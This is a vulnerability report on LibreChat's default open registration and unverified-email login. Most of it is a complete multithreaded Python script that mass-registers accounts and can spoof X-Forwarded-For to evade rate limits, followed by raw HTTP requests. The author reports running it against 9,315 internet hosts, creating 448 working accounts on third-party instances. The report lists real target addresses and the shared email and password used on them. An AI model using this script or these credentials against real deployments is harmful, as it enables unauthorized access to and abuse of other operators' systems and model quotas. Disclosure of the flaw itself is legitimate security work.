# LibreChat — Default Open Registration and Unverified-Email Login Allow Mass Account Creation on Public Instances

Vulnerability type: Insecure default configuration / registration and authentication flow flaw (CWE-1188 / CWE-287 / CWE-306)

Product: LibreChat (LibreChat-AI/LibreChat) open-source LLM chat platform

Affected version: LibreChat main branch (verified against the local source copy on 2026-12-23; `api/server/services/AuthService.js` and the other files match upstream). The official `.env.example` defaults `ALLOW_REGISTRATION=true` (line 982) and `ALLOW_UNVERIFIED_EMAIL_LOGIN=true` (line 993). Measured surface: on 2026-11-18, 9,315 LibreChat candidate addresses exported from FOFA were probed in bulk; 4,398 were confirmed as LibreChat, `/api/config` reported open registration on 964 of them, **476** returned HTTP 200 directly from registration, and **448** **logged in successfully with the same email and password immediately after** receiving “Please check your email to verify your email address.” (role=USER).

(SHA-256 of the audited source files (local `C:\A-Work\github项目\LibreChat-main\LibreChat-main`, main 2026-12-23): `.env.example` `8d375f82876d89eda51cfdf8d2a745df373e2ad0797cf7202c0d3c6f082560fa`; `api/server/routes/config.js` `b2a4530322f3a7a0450bc2462a30c3399707562614afbdd45b650d240ca68bab`; `api/server/routes/auth.js` `d0643b56f8094b288132384d67d7c2f9339b5c88642160b78805fe2899eba4f9`; `api/server/services/AuthService.js` `fcedc92a3c0f2aeb460b79b5674b8ba1857be2d1774834767251b3739cac10e2`; `api/server/middleware/validateRegistration.js` `022d04b5d058ac888eff423117eb5299ad43876f76af2d04a0bd412565e9ac2b`; `api/server/middleware/checkInviteUser.js` `f677570ae496324c558d00bb6149a2edcdbb71e951ddf4cfc9a4a2bc8ad53f1c`; `api/server/middleware/limiters/registerLimiter.js` `d169ed0c27fd91a2aae0d4c5738d64b21ce4ce8adad1d07beb08a6e04ad1456c`; `api/server/index.js` `5d11f22ff3e49a3ab73b29b155928bb261f20d3f3ee19d702ff199d505791336`)

Prerequisites: the target is deployed with the official `.env.example` (default template) and reachable from the internet; `GET /api/config` returns `registrationEnabled: true`. The attacker needs no existing account, no invite code and no email verification.

Proof-of-concept video: none (this is bulk interface abuse; the evidence is the scan results of 9,315 targets and the list of 448 registered accounts: `C:\A-Work\LibreChat\result.txt`, `registerable.txt`, `accounts.jsonl`)

# Vendor proof:

LibreChat official repository (MIT): https://github.com/LibreChat-AI/LibreChat

Official default environment template `.env.example`: https://github.com/LibreChat-AI/LibreChat/blob/main/.env.example

Registration router: https://github.com/LibreChat-AI/LibreChat/blob/main/api/server/routes/auth.js

> [Figure: LibreChat GitHub repository page]
>
> ![image-20261223205349909](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223205349909.png)

> [Figure: the Registration and Login section of .env.example (ALLOW_REGISTRATION=true / ALLOW_UNVERIFIED_EMAIL_LOGIN=true)]
>
> ![image-20261223205425915](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223205425915.png)

## 1. Vulnerability Description

LibreChat exposes its registration switch through the `registrationEnabled` field of `/api/config`, which is derived from the environment variable `ALLOW_REGISTRATION`. The official `.env.example` ships `ALLOW_REGISTRATION=true`, `ALLOW_EMAIL_LOGIN=true` and `ALLOW_UNVERIFIED_EMAIL_LOGIN=true` as defaults. When deployed from the template (copying `.env.example` to `.env`) without manually disabling them, an instance opens self-registration to the internet by default, and newly registered accounts **can log in without any email verification**.

The actual request chain: `POST /api/auth/register` passes through `requirePreAuthTenantContext → registerLimiter → checkBan → checkInviteUser → validateRegistration → registrationController`. `checkInviteUser` calls `next()` directly when the request body has no `token` (no invite code required), and `validateRegistration` calls `next()` when `ALLOW_REGISTRATION` is true. After creating the account, `registerUser()` always returns `{"message":"Please check your email to verify your email address."}`, but with `ALLOW_UNVERIFIED_EMAIL_LOGIN=true` the account can log in immediately (the login flow does not check `emailVerified`). In the script's measured samples a `register_http=200` is immediately followed by `login=ok role=USER`, which confirms this.

Registration rate limiting is 5 attempts per IP per 60 minutes (`REGISTER_WINDOW=60`, `REGISTER_MAX=5`); the official default is `TRUST_PROXY=1` (`app.set('trust proxy', trustedProxy)`), and the script provides a `USE_XFF` switch that sends a random `X-Forwarded-For` per request to bypass per-IP rate limiting.

### 1.1 `/api/config` reports the registration switch

```javascript
// api/server/routes/config.js:112-118
  serverDomain: process.env.DOMAIN_SERVER || 'http://localhost:3080',
  emailLoginEnabled,
  registrationEnabled: !ldap?.enabled && isEnabled(process.env.ALLOW_REGISTRATION),
  socialLoginEnabled: isEnabled(process.env.ALLOW_SOCIAL_LOGIN),
  emailEnabled: checkEmailConfig(),
  passwordResetEnabled,
  twoFactorAuthenticationRequired: isEnabled(process.env.ENFORCE_TWO_FACTOR_AUTHENTICATION),
```

`GET /api/config` requires no authentication, so any scanner can use it to filter LibreChat instances with open registration (the script's `probe_config()` relies on `registrationEnabled`).

> [Code screenshot C1] `api/server/routes/config.js:112-118` — `registrationEnabled: !ldap?.enabled && isEnabled(process.env.ALLOW_REGISTRATION)`
>
> [Code screenshot C2] `api/server/routes/config.js:100-120` — the full payload returned by `/api/config` (appTitle, registrationEnabled, emailEnabled, etc.)
>
> ![image-20261223205510911](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223205510911.png)

### 1.2 Official `.env.example` defaults

```dotenv
# .env.example:976-993
#========================#
# Registration and Login #
#========================#

ALLOW_EMAIL_LOGIN=true
# ALLOW_EMAIL_LOGIN_OVERRIDE=false # note: permits direct API email login while ALLOW_EMAIL_LOGIN=false; each use is logged
ALLOW_REGISTRATION=true
ALLOW_SOCIAL_LOGIN=false
ALLOW_SOCIAL_REGISTRATION=false
# A successful password reset invalidates existing sessions and bearer tokens, independently of 2FA enforcement.
ALLOW_PASSWORD_RESET=false
# ...
ALLOW_UNVERIFIED_EMAIL_LOGIN=true
```

- `ALLOW_REGISTRATION=true`: self-registration is open by default after installation;
- `ALLOW_UNVERIFIED_EMAIL_LOGIN=true`: accounts with unverified email addresses may log in by default (`AuthService.js:460` reads it into `disableTTL`). Even though the registration response tells the user to check their email, the account is usable immediately.

> [Code screenshot C3] `.env.example:976-993` — `ALLOW_REGISTRATION=true` and `ALLOW_UNVERIFIED_EMAIL_LOGIN=true`
>
> ![image-20261223205628764](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223205628764.png)

### 1.3 Registration route and middleware chain

```javascript
// api/server/routes/auth.js:99-107
router.post(
  '/register',
  requirePreAuthTenantContext,
  middleware.registerLimiter,
  middleware.checkBan,
  middleware.checkInviteUser,
  middleware.validateRegistration,
  registrationController,
);
```

```javascript
// api/server/middleware/validateRegistration.js:1-15
function validateRegistration(req, res, next) {
  if (req.invite) {
    return next();
  }

  if (isEnabled(process.env.ALLOW_REGISTRATION)) {
    next();
  } else {
    return res.status(403).json({
      message: 'Registration is not allowed.',
    });
  }
}
```

```javascript
// api/server/middleware/checkInviteUser.js:7-13
async function checkInviteUser(req, res, next) {
  const token = req.body.token;

  if (!token || token === 'undefined') {
    next();       // no token in the body: skip the invite check and continue
    return;
  }
```

In other words: under a default deployment (`ALLOW_REGISTRATION=true`), a registration request **needs no invite code** and goes straight to `registrationController → registerUser(req.body)`.

> [Code screenshot C4] `api/server/routes/auth.js:99-107` — the middleware chain of the `/register` route
>
> ![image-20261223205702223](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223205702223.png)

> [Code screenshot C5] `api/server/middleware/validateRegistration.js:1-15` — `next()` when `ALLOW_REGISTRATION` is true
>
> ![image-20261223205812363](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223205812363.png)

> [Code screenshot C6] `api/server/middleware/checkInviteUser.js:7-13` — `next()` directly when there is no `token`; no invite code required
>
> ![image-20261223205833543](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223205833543.png)

### 1.4 `registerUser()`: creates the account, always answers "please verify your email", but unverified accounts can still log in

```javascript
// api/server/services/AuthService.js:400-412
const registerUser = async (user, additionalData = {}) => {
  const result = registerSchema.safeParse(user);
  if (!result.success) {
    ...
    return { status: 404, message: errorMessage };
  }

  const { email, password, name, username } = result.data;
```

```javascript
// api/server/services/AuthService.js:424-431
  // Only the first user in the unscoped, single-tenant deployment bootstraps ADMIN.
  const [existingUser, userCount] = await Promise.all([
    findUser({ email }, 'email _id'),
    tenantId ? null : countUsers(),
  ]);
  const role =
    trustedAdditionalData.role ?? (userCount === 0 ? SystemRoles.ADMIN : SystemRoles.USER);
```

```javascript
// api/server/services/AuthService.js:459-477
  const emailEnabled = checkEmailConfig();
  const disableTTL = isEnabled(process.env.ALLOW_UNVERIFIED_EMAIL_LOGIN);

  const newUser = await createUser(newUserData, appConfig.balance, disableTTL, true);
  newUserId = newUser._id;
  if (emailEnabled && !newUser.emailVerified) {
    await sendVerificationEmail({
      _id: newUserId,
      email,
      name,
    });
  } else {
    await updateUser(newUserId, { emailVerified: true });
  }

  /** `userCreated` separates this from the identical 200 returned when the email is
   * already in use ... */
  return { status: 200, message: genericVerificationMessage, userCreated: true };
```

- `genericVerificationMessage = 'Please check your email to verify your email address.'` (`AuthService.js:76`); both "created successfully" and "email already exists" return the same 200 message;
- `ALLOW_UNVERIFIED_EMAIL_LOGIN=true` (the `.env.example:993` default) is read into `disableTTL`, so accounts are not blocked by an "unverified" state; in the login route (`api/server/routes/auth.js:73-84`: `/login` → `requireLocalAuth` → `loginController`) there is no `emailVerified` check anywhere in the code path apart from the email-verification flow itself;
- Measured (448 instances): the registration response `{"message": "Please check your email to verify your email address."}` is immediately followed by `login=ok role=USER`.

> [Code screenshot C7] `api/server/services/AuthService.js:400-412` — `registerSchema.safeParse(user)` then reads `email/password/name/username`
>
> ![image-20261223205911774](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223205911774.png)

> [Code screenshot C8] `api/server/services/AuthService.js:459-477` — `disableTTL = isEnabled(process.env.ALLOW_UNVERIFIED_EMAIL_LOGIN)`, `createUser(...)`, always returns `genericVerificationMessage`
>
> ![image-20261223205941068](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223205941068.png)

> [Code screenshot C9] `api/server/routes/auth.js:73-84` — the `/login` route (`requireLocalAuth` → `loginController`), with no `emailVerified` check
>
> ![image-20261223210008638](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223210008638.png)

### 1.5 Registration rate limiting and `X-Forwarded-For`

```javascript
// api/server/middleware/limiters/registerLimiter.js:6-32
const { REGISTER_WINDOW = 60, REGISTER_MAX = 5, REGISTRATION_VIOLATION_SCORE: score } = process.env;
const windowMs = REGISTER_WINDOW * 60 * 1000;
const max = REGISTER_MAX;
...
const limiterOptions = {
  windowMs,
  max,
  handler,
  keyGenerator: removePorts,
  store: limiterCache('register_limiter'),
};

const registerLimiter = rateLimit(limiterOptions);
```

- By default at most 5 registrations per IP per 60 minutes (`REGISTER_MAX=5`);
- `api/server/index.js:127-133` reads `TRUST_PROXY` (`.env.example:94` defaults to `TRUST_PROXY=1`), `app.set('trust proxy', trusted_proxy)` (`api/server/index.js:234`), and the request IP is taken from `X-Forwarded-For`; with `USE_XFF=True` the script generates a random `X-Forwarded-For` for every request, which bypasses the per-IP registration limit. The scan results contain HTTP 429 (27 targets) and 403 (164 targets), showing that some targets do rate-limit/block, but 448 still registered successfully overall.

> [Code screenshot C10] `api/server/middleware/limiters/registerLimiter.js:6-32` — `REGISTER_MAX=5` and `keyGenerator: removePorts`
>
> ![image-20261223210038518](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223210038518.png)

> [Code screenshot C11] `api/server/index.js:127-133, 234` — `TRUST_PROXY` and `app.set('trust proxy', trusted_proxy)`
>
> ![image-20261223210117202](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223210117202.png)
>
> ![image-20261223210129641](./LibreChat_Default_Open_Registration_Mass_Account_Creation_EN.assets/image-20261223210129641.png)

### 1.6 Measured bulk results

On 2026-11-18, `batch_register.py` was run against the LibreChat candidate addresses exported from FOFA (`fofa导出结果_1794980580296.xlsx` → `url.txt`, 9,315 entries; 20 threads, single account `email=4fucc@outlook.com` / `username=111121` / `password=Passw0rd!123`):

| Result | Count |
|--------|-------|
| Total (deduplicated URLs) | 9,315 |
| Not a target / unreachable | 4,917 |
| Confirmed LibreChat (`librechat=True`) | 4,398 |
| Registration disabled (`registrationEnabled=False`) | 3,434 |
| Registration open (`registrationEnabled=True`) | 964 |
| Registration returned HTTP 200 | 476 |
| Registered successfully and logged in immediately (role=USER) | **448** |
| Registration returned success but login failed | 28 |
| Role ADMIN | 0 |

The list of the 448 "registerable and loginable" instances is in `C:\A-Work\LibreChat\registerable.txt` and `accounts.jsonl` (one JSON per line: `{"url":..., "email":"4fucc@outlook.com","username":"111121","password":"Passw0rd!123"}`). The same list was submitted as the `1.txt` attachment of the `LibreChat-1-RCE` submission.

Sample lines (`result.txt`):

```
[+] 可注册可登录	http://130.61.175.194	librechat=True title='LibreChat' registrationEnabled=True | register_http=200 body={"message": "Please check your email to verify your email address."} | login=ok role=USER
[+] 可注册可登录	https://ai.experienz.co.uk	librechat=True title='LibreChat' registrationEnabled=True | register_http=200 body={"message": "Please check your email to verify your email address."} | login=ok role=USER
[+] 可注册可登录	https://chat.10476.com	librechat=True title='向导AI' registrationEnabled=True | register_http=200 body={"message": "Please check your email to verify your email address."} | login=ok role=USER
```

Impact:

1. Any internet user can register for free and log in directly on a large number of production LibreChat instances, gaining all logged-in features — chat, model invocation, file upload, Agent/Tool, etc. — consuming the deployer's model quota and abusing its exposure;
2. This is a prerequisite for later vulnerabilities that require an "authenticated user" (Actions/MCP/file upload, etc.), lowering the exploitation bar;
3. The same email/username/password works across all 448 instances, forming cross-platform bulk account management (the account list has been compiled);
4. Because `.env.example` is the official default template, the risk is systemic rather than a single misconfiguration.

## Exploit Script

`PoC\batch_register.py` (the original script, copied from `E:\code\Desktop\work\02\src\python-code\垃圾箱\垃圾\供应链\LibreChat\batch_register.py`; Python 3 + requests, 20 threads, results written in real time to txt/jsonl; `PoC\batch_register_random_email.py` is the other version in the same folder, which generates random emails `lc_<rand>@<domain>`):

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
LibreChat 批量注册可用性检测（全变量版，无命令行参数，结果写文件）

用法:
    1. 改下面 ===== 运行配置 ===== 和 ===== 账号配置 =====
    2. 直接运行:  python batch_register.py

特点:
    - 屏幕只打印进度和最终汇总, 不会刷屏;
    - 每个目标的结果实时写入 result.txt, 中途中断也不丢;
    - 可注册账号写入 registerable.txt / accounts.jsonl / accounts.json;
    - 注册成功但登录失败写入 registered.txt;
    - 完整结构化结果写入 register_results.json。

仅用于已获得授权的安全测试。



批量注册了，然后
4fucc@outlook.com
Passw0rd!123
登录之后就是个web端的可以弄
"""
import json
import os
import random
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

# Windows 控制台默认 GBK, 避免中文进度/汇总打印报 UnicodeEncodeError
try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

# ============================== 运行配置 ==============================
URLS_FILE = r"C:\A-Work\LibreChat\url.txt"   # URL 列表文件, 一行一个; 支持相对/绝对路径
URLS = []                # 也可以直接把 URL 填在这个列表里, 例如 ["http://1.2.3.4:3080"]
                         # 列表非空时优先用列表, 忽略 URLS_FILE

THREADS = 20             # 并发线程数
TIMEOUT = 10             # 单请求超时(秒)
CHECK_ONLY = False       # True = 只探测是否开放注册, 不创建账号
FORCE = False            # True = 非 LibreChat / 探测失败也尝试注册
USE_XFF = False          # True = 每个请求伪造不同 X-Forwarded-For, 绕过目标 IP 限流
VERIFY_TLS = False       # False = 忽略自签证书错误; True = 校验证书
PROXY = None             # 例如 "http://127.0.0.1:8080"; 不用就 None
OUTDIR = "."             # 结果输出目录

VERBOSE = False          # False = 屏幕只显示进度; True = 每个 URL 都打印一行
PROGRESS_EVERY = 50      # 非 VERBOSE 时, 每处理 N 个目标打印一次进度
RESULT_TXT = r"C:\A-Work\LibreChat\result.txt"          # 每个目标的逐行结果(实时写入)
REGISTERABLE_TXT = r"C:\A-Work\LibreChat\registerable.txt"  # 可注册且可登录的 URL
REGISTERED_TXT = r"C:\A-Work\LibreChat\registered.txt"      # 注册返回成功但登录失败的 URL
ACCOUNTS_JSONL = r"C:\A-Work\LibreChat\accounts.jsonl"      # 可用账号, 一行一个 JSON(实时写入)

# ============================== 账号配置 ==============================
# 注册表单里的四项数据, 直接在这里改。
NAME = "111121"
USERNAME = "111121"
EMAIL = "4fucc@outlook.com"
PASSWORD = "Passw0rd!123"

# 目标提示 "The email address provided cannot be used" 时, 说明目标开了注册邮箱
# 域名白名单, 把 EMAIL 换成它允许的域名(通常是目标自己的域名)后重跑。
# 约束: 密码至少 8 位; 姓名至少 3 位; 用户名只能是字母/数字/下划线。
# ======================================================================

UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

BASE_HEADERS = {
    "User-Agent": UA,
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US,en;q=0.9",
}

MSG_DOMAIN_NOT_ALLOWED = "The email address provided cannot be used"
MSG_EMAIL_IN_USE = "Email already exists"

print_lock = threading.Lock()
file_lock = threading.Lock()

_fh_result = None
_fh_registerable = None
_fh_registered = None
_fh_accounts = None


def log(msg):
    with print_lock:
        print(msg, flush=True)


def status_tag(r):
    if r["register_ok"]:
        return "[+] 可注册可登录"
    if r.get("registered"):
        return "[~] 注册成功但登录失败"
    if r["registration_enabled"] is True:
        return "[~] 开放注册(未确认)"
    if r["librechat"]:
        return "[-] LibreChat/注册关闭"
    return "[?] 非目标/不可达"


def write_line(fh, line):
    with file_lock:
        fh.write(line + "\n")
        fh.flush()


def open_outputs():
    global _fh_result, _fh_registerable, _fh_registered, _fh_accounts
    os.makedirs(OUTDIR, exist_ok=True)
    _fh_result = open(os.path.join(OUTDIR, RESULT_TXT), "w", encoding="utf-8")
    _fh_registerable = open(os.path.join(OUTDIR, REGISTERABLE_TXT), "w", encoding="utf-8")
    _fh_registered = open(os.path.join(OUTDIR, REGISTERED_TXT), "w", encoding="utf-8")
    _fh_accounts = open(os.path.join(OUTDIR, ACCOUNTS_JSONL), "w", encoding="utf-8")
    _fh_result.write("# LibreChat batch register  %s\n" % time.strftime("%Y-%m-%d %H:%M:%S"))
    _fh_result.write("# 状态\tURL\t详情\n")


def close_outputs():
    for fh in (_fh_result, _fh_registerable, _fh_registered, _fh_accounts):
        try:
            fh.close()
        except Exception:
            pass


def record_result(r):
    """把单个目标的结果实时写入文件, 屏幕只按配置输出。"""
    tag = status_tag(r)
    detail = (r.get("detail") or "").replace("\t", " ").replace("\n", " ")
    write_line(_fh_result, "%s\t%s\t%s" % (tag, r["url"], detail))

    if r["register_ok"]:
        write_line(_fh_registerable, r["url"])
        acct = r.get("account") or {}
        write_line(_fh_accounts, json.dumps(acct, ensure_ascii=False))
    elif r.get("registered"):
        write_line(_fh_registered, r["url"])

    if VERBOSE:
        log("%s %s  %s" % (tag, r["url"], detail[:200]))


def build_creds():
    return {
        "email": EMAIL,
        "name": NAME,
        "username": USERNAME,
        "password": PASSWORD,
        "confirm_password": PASSWORD,
    }


def normalize_url(raw):
    u = raw.strip()
    if not u or u.startswith("#"):
        return None
    if not re.match(r"^https?://", u, re.I):
        u = "http://" + u
    return u.rstrip("/")


def maybe_xff():
    if not USE_XFF:
        return None
    return "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255),
                            random.randint(0, 255), random.randint(1, 254))


def session_for(base):
    s = requests.Session()
    s.verify = VERIFY_TLS
    s.headers.update(BASE_HEADERS)
    if PROXY:
        s.proxies.update({"http": PROXY, "https": PROXY})
    return s


def json_or_text(resp, limit=300):
    try:
        data = resp.json()
        if isinstance(data, (dict, list)):
            return json.dumps(data, ensure_ascii=False)[:limit]
    except Exception:
        pass
    return (resp.text or "").replace("\n", " ")[:limit]


def probe_config(sess, base):
    hdrs = dict(BASE_HEADERS)
    xff = maybe_xff()
    if xff:
        hdrs["X-Forwarded-For"] = xff
    try:
        r = sess.get(base + "/api/config", headers=hdrs, timeout=TIMEOUT, allow_redirects=True)
    except requests.RequestException as e:
        return False, None, "config_error: %s" % e.__class__.__name__
    if r.status_code != 200:
        return False, None, "config_http_%s" % r.status_code
    try:
        data = r.json()
    except ValueError:
        return False, None, "config_not_json"
    if not isinstance(data, dict):
        return False, None, "config_unexpected"
    is_lc = any(k in data for k in ("appTitle", "serverDomain", "registrationEnabled",
                                    "emailLoginEnabled", "socialLoginEnabled"))
    reg = data.get("registrationEnabled")
    title = data.get("appTitle") or data.get("serverDomain") or ""
    detail = "librechat=%s title=%r registrationEnabled=%s" % (is_lc, title, reg)
    return is_lc, reg, detail


def attempt_login(sess, base, creds):
    hdrs = dict(BASE_HEADERS)
    hdrs["Content-Type"] = "application/json"
    xff = maybe_xff()
    if xff:
        hdrs["X-Forwarded-For"] = xff
    try:
        r = sess.post(base + "/api/auth/login",
                      json={"email": creds["email"], "password": creds["password"]},
                      headers=hdrs, timeout=TIMEOUT, allow_redirects=False)
    except requests.RequestException as e:
        return False, "login_error: %s" % e.__class__.__name__
    try:
        data = r.json()
    except ValueError:
        data = {}
    token = data.get("token") if isinstance(data, dict) else None
    user = data.get("user") if isinstance(data, dict) else None
    if r.status_code == 200 and token:
        return True, "login=ok role=%s" % (user or {}).get("role")
    msg = ""
    if isinstance(data, dict):
        msg = data.get("message") or data.get("error") or ""
    return False, "login_http=%s msg=%s" % (r.status_code, str(msg)[:120])


def attempt_register(sess, base):
    creds = build_creds()
    hdrs = dict(BASE_HEADERS)
    hdrs["Content-Type"] = "application/json"
    hdrs["Origin"] = base
    hdrs["Referer"] = base + "/login"
    xff = maybe_xff()
    if xff:
        hdrs["X-Forwarded-For"] = xff
    try:
        r = sess.post(base + "/api/auth/register", json=creds, headers=hdrs,
                      timeout=TIMEOUT, allow_redirects=False)
    except requests.RequestException as e:
        return False, creds, "register_error: %s" % e.__class__.__name__

    body = json_or_text(r)
    detail = "register_http=%s body=%s" % (r.status_code, body)

    if MSG_DOMAIN_NOT_ALLOWED.lower() in body.lower():
        return False, creds, detail + " | 目标限制邮箱域名, 请改顶部 EMAIL 为它允许的域名"

    if r.status_code not in (200, 201):
        return False, creds, detail

    login_ok, login_detail = attempt_login(sess, base, creds)
    if not login_ok and MSG_EMAIL_IN_USE.lower() in body.lower():
        login_detail += " | 该邮箱已在目标上注册过, 用脚本顶部同一密码尝试登录"
    return login_ok, creds, detail + " | " + login_detail


def check_one(base):
    result = {
        "url": base,
        "reachable": False,
        "librechat": False,
        "registration_enabled": None,
        "registered": False,
        "login_ok": False,
        "register_ok": False,
        "detail": "",
        "account": None,
    }
    sess = session_for(base)
    is_lc, reg, detail = probe_config(sess, base)
    result["librechat"] = bool(is_lc)
    result["registration_enabled"] = reg
    result["reachable"] = not detail.startswith("config_error")
    result["detail"] = detail

    if CHECK_ONLY:
        return result
    if not is_lc and not FORCE:
        result["detail"] += " | skipped (not LibreChat)"
        return result
    if reg is False and not FORCE:
        result["detail"] += " | skipped (registration disabled)"
        return result

    ok, creds, reg_detail = attempt_register(sess, base)
    result["detail"] += " | " + reg_detail
    result["registered"] = "register_http=200" in reg_detail or "register_http=201" in reg_detail
    result["login_ok"] = bool(ok)
    result["register_ok"] = bool(ok)
    if ok:
        result["account"] = {
            "url": base,
            "email": creds["email"],
            "username": creds["username"],
            "password": creds["password"],
        }
    return result


def load_urls():
    seen = set()
    out = []
    raw_list = URLS if URLS else None
    if raw_list is None:
        if not os.path.isfile(URLS_FILE):
            print("[-] 找不到 URL 列表文件: %s" % os.path.abspath(URLS_FILE))
            print("    请修改脚本顶部的 URLS_FILE, 或直接把 URL 填进 URLS 列表")
            return []
        with open(URLS_FILE, "r", encoding="utf-8", errors="ignore") as f:
            raw_list = f.readlines()
    for line in raw_list:
        u = normalize_url(line)
        if u and u not in seen:
            seen.add(u)
            out.append(u)
    return out


def main():
    urls = load_urls()
    if not urls:
        return 1

    open_outputs()
    log("[*] 账号: name=%s username=%s email=%s" % (NAME, USERNAME, EMAIL))
    log("[*] 目标数量: %d, 线程: %d, 超时: %ss, 模式: %s"
        % (len(urls), THREADS, TIMEOUT, "仅探测" if CHECK_ONLY else "注册验证"))
    log("[*] 结果目录: %s" % os.path.abspath(OUTDIR))

    results = []
    done = 0
    total = len(urls)
    started = time.time()
    try:
        with ThreadPoolExecutor(max_workers=max(1, THREADS)) as pool:
            futures = {pool.submit(check_one, u): u for u in urls}
            for fut in as_completed(futures):
                try:
                    r = fut.result()
                except Exception as e:  # 兜底, 不让单目标异常中断
                    r = {"url": futures[fut], "reachable": False, "librechat": False,
                         "registration_enabled": None, "registered": False, "login_ok": False,
                         "register_ok": False, "detail": "unexpected: %r" % e, "account": None}
                results.append(r)
                record_result(r)

                done += 1
                if not VERBOSE and (done % PROGRESS_EVERY == 0 or done == total):
                    with print_lock:
                        sys.stdout.write("\r[*] 进度 %d/%d  已成功 %d   "
                                         % (done, total, sum(1 for x in results if x["register_ok"])))
                        sys.stdout.flush()
    finally:
        close_outputs()

    if not VERBOSE:
        sys.stdout.write("\n")

    results.sort(key=lambda x: (not x["register_ok"], x["url"]))
    ok = [r for r in results if r["register_ok"]]
    openreg = [r for r in results if r["registration_enabled"] is True]

    with open(os.path.join(OUTDIR, "register_results.json"), "w", encoding="utf-8") as f:
        json.dump(results, f, ensure_ascii=False, indent=2)
    with open(os.path.join(OUTDIR, "accounts.json"), "w", encoding="utf-8") as f:
        json.dump([r["account"] for r in ok], f, ensure_ascii=False, indent=2)

    elapsed = time.time() - started
    print("=" * 60)
    print("总数 %d | LibreChat %d | 开放注册 %d | 注册返回成功 %d | 可注册且可登录 %d"
          % (len(results), sum(1 for r in results if r["librechat"]),
             len(openreg), sum(1 for r in results if r.get("registered")), len(ok)))
    print("耗时 %.1fs | 结果目录: %s" % (elapsed, os.path.abspath(OUTDIR)))
    print("  %s          每个目标的逐行结果" % RESULT_TXT)
    print("  %s     可注册且可登录的 URL" % REGISTERABLE_TXT)
    print("  %s          注册成功但登录失败的 URL" % REGISTERED_TXT)
    print("  %s         可用账号(一行一个 JSON)" % ACCOUNTS_JSONL)
    print("  accounts.json / register_results.json")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

Minimal raw HTTP requests (no script needed):

```
GET /api/config HTTP/1.1
Host: TARGET
Accept: application/json

→ 200 {"appTitle":"LibreChat","registrationEnabled":true, ...}

POST /api/auth/register HTTP/1.1
Host: TARGET
Content-Type: application/json
Origin: http://TARGET
Referer: http://TARGET/login

{"email":"4fucc@outlook.com","name":"111121","username":"111121","password":"Passw0rd!123","confirm_password":"Passw0rd!123"}

→ 200 {"message":"Please check your email to verify your email address."}

POST /api/auth/login HTTP/1.1
Host: TARGET
Content-Type: application/json

{"email":"4fucc@outlook.com","password":"Passw0rd!123"}

→ 200 {"token":"<jwt>","user":{"role":"USER", ...}}
```

# Code Analysis

## 1. Data flow

```
Unauthenticated attacker
  │  GET /api/config
  ▼
api/server/routes/config.js:114
  registrationEnabled = !ldap?.enabled && isEnabled(process.env.ALLOW_REGISTRATION)
  │  .env.example:982  ALLOW_REGISTRATION=true (default template)
  ▼  returns registrationEnabled: true
POST /api/auth/register   {"email","name","username","password","confirm_password"}
  ▼
api/server/routes/auth.js:99-107
  requirePreAuthTenantContext → registerLimiter → checkBan
  → checkInviteUser (no token → next(); no invite code required)
  → validateRegistration (ALLOW_REGISTRATION true → next())
  → registrationController → registerUser(req.body)
  ▼
api/server/services/AuthService.js:400-477
  registerSchema.safeParse → validate fields
  role = userCount===0 ? ADMIN : USER
  disableTTL = isEnabled(process.env.ALLOW_UNVERIFIED_EMAIL_LOGIN)   // .env.example:993 default true
  createUser(...) → (verification email is sent when emailEnabled) → always returns
  {"message":"Please check your email to verify your email address."}
  ▼
POST /api/auth/login   {"email","password"}
  ▼
api/server/routes/auth.js:73-84  requireLocalAuth → loginController
  │  the login path does not check emailVerified (in the source, emailVerified is only used by the email-verification flow)
  ▼
HTTP 200 returns JWT + user (role=USER) → anonymous → registered → authenticated account
```

## 2. Default configuration (the "insecure defaults" of the official template)

- `.env.example:980-993`: `ALLOW_EMAIL_LOGIN=true`, `ALLOW_REGISTRATION=true`, `ALLOW_UNVERIFIED_EMAIL_LOGIN=true`;
- `.env.example:94`: `TRUST_PROXY=1`; `api/server/index.js:132,234` trusts the first proxy hop by default, and `X-Forwarded-For` participates in the rate-limit key;
- Official deployment documentation and one-click SaaS deployments generally require copying `.env.example` to `.env`; most operators will not proactively change the two `true` values to `false`;
- `/api/config` exposes `registrationEnabled` directly, providing a ready-made fingerprint for bulk-filtering instances with open registration.

## 3. Registration and login flow

- Registration needs only five fields — `email / name / username / password / confirm_password` (the script's `build_creds()`); no email verification code and no invite code (when the `token` field is absent, `checkInviteUser` simply lets the request through);
- After `registerSchema.safeParse` validation the account is created; the response message is deliberately identical for "newly created" and "email already exists" (both return the same 200), preventing user enumeration, but this does not hinder bulk registration either;
- With `ALLOW_UNVERIFIED_EMAIL_LOGIN=true`, `disableTTL=true`, i.e. the account is not set to an expired/unverified state because of "unverified"; the login route never reads `emailVerified`;
- Measured: 448 instances returned `login=ok role=USER` immediately after registration; another 28 were "registration succeeded but login failed" (possibly the target requires email verification first, enables 2FA, or has an email blocklist).

## 4. Why it can be done in bulk (limits of the rate limiter)

